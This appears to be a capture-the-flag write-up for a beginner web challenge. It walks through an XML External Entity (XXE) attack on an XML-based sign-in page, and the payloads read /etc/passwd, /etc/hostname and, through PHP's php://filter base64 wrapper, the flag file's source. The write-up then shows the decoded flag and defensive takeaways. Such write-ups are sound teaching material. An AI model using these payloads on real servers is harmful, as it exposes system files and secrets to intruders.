# OWASP Level 0x15 – You Shall Not Parse!!

**Category:** Web  
**Vulnerability:** XML External Entity (XXE)  
**CWE:** CWE-611 – Improper Restriction of XML External Entity Reference  
**Difficulty:** Beginner

## 1. Understanding the Challenge

The challenge presented a sign-in page and mentioned:

> We authenticate on the basis of XML files.

It also provided a sample XML file:

```xml
<creds>
    <uname>sampleuname</uname>
    <pass>samplepass</pass>
</creds>
```

The title, **"You Shall Not Parse!!"**, was another important hint. Parsing means reading and interpreting a document's structure. Since the application used XML for authentication, this made me suspect that the XML parser might be vulnerable.

I decided to investigate whether the parser allowed external entity declarations.

## 2. Testing for XXE

I created an XML file named `xxe.xml` containing an external entity that referenced `/etc/passwd`:

```xml
<?xml version="1.0"?>
<!DOCTYPE creds [
    <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<creds>
    <uname>&xxe;</uname>
    <pass>samplepass</pass>
</creds>
```

After uploading the file, the application processed the external entity and displayed the contents of `/etc/passwd`.

This confirmed that the XML parser was vulnerable to **XML External Entity (XXE)** attacks and could access files on the server.

## 3. Testing Local File Access

To further confirm file access, I changed the entity to read `/etc/hostname`:

```xml
<!ENTITY xxe SYSTEM "file:///etc/hostname">
```

The application returned:

```text
9c25e046004c
```

This confirmed that we could read local files through the XML parser.

## 4. Finding and Reading the Flag

Since the application was PHP-based, I tried a common web-server document-root location: `/var/www/html/`. I suspected that the flag file might be located there, so I tested the path `/var/www/html/flag.php`.

Because directly reading PHP source through an external entity can be problematic, I used PHP's `php://filter` wrapper to Base64-encode the file contents before returning them.

I used the following XML payload:

```xml
<?xml version="1.0"?>
<!DOCTYPE creds [
    <!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/var/www/html/flag.php">
]>
<creds>
    <uname>&xxe;</uname>
    <pass>samplepass</pass>
</creds>
```

After uploading it, the application returned the following Base64 string:

```text
PD9waHAKCSRmbGFnPSJvc3dhcHs1MzA1N2Q4YjVmNTIwZjQ5YjNjZmJkMzBjN2VkMDdkMH0iOwo/Pgo=
```

I decoded it using the terminal:

```bash
echo -n 'PD9waHAKCSRmbGFnPSJvc3dhcHs1MzA1N2Q4YjVmNTIwZjQ5YjNjZmJkMzBjN2VkMDdkMH0iOwo/Pgo=' | base64 -d
```

The decoded PHP source revealed the flag.

## 5. Flag

```text
oswap{53057d8b5f520f49b3cfbd30c7ed07d0}
```

## 6. Why Was the Application Vulnerable?

The application processed user-uploaded XML files without properly restricting external entity references.

By declaring an external entity with a `SYSTEM` identifier, I could make the XML parser read local files from the server.

This is known as an **XML External Entity (XXE) vulnerability**.

The `php://filter` wrapper allowed me to Base64-encode the contents of the PHP file so that its source could be retrieved through the XML response.

## 7. Key Takeaways

- XML parsers should not allow untrusted XML to resolve external entities.
- XXE can lead to local file disclosure and exposure of sensitive server-side files.
- PHP's `php://filter` wrapper can encode file contents before they are returned.
- The title and the application's mention of XML authentication were useful clues when identifying the vulnerability.
